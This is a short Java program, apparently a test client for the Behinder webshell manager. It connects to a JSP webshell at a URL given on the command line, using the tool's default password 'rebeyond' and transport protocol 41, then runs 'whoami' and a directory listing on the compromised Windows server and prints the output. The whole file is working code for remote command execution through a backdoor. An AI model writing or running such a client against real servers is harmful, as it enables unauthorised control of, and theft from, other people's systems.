import net.rebeyond.behinder.core.ShellService;
import org.json.JSONObject;

/** JSP B 版 × 传输协议 id=41（c6e_cls）测试 */
public class WireJsp {
    public static void main(String[] a) throws Exception {
        JSONObject sh = new JSONObject();
        sh.put("url", a[0]);
        sh.put("type", "jsp");
        sh.put("password", "rebeyond");
        sh.put("transProtocolId", 41);
        sh.put("id", 0);
        sh.put("headers", "");
        ShellService svc = new ShellService(sh);
        System.out.println("[1] doConnect = " + svc.doConnect());
        JSONObject r = svc.runCmd("whoami", "C:/");
        System.out.println("[2] runCmd whoami: status=" + r.optString("status")
                + " msg=[" + r.optString("msg").trim().replace("\r", "") + "]");
        JSONObject r2 = svc.runCmd("dir /b C:\\", "C:/");
        String m2 = r2.optString("msg");
        System.out.println("[3] runCmd dir: status=" + r2.optString("status")
                + " lines=" + (m2.isEmpty() ? 0 : m2.replace("\r", "").split("\n").length));
    }
}
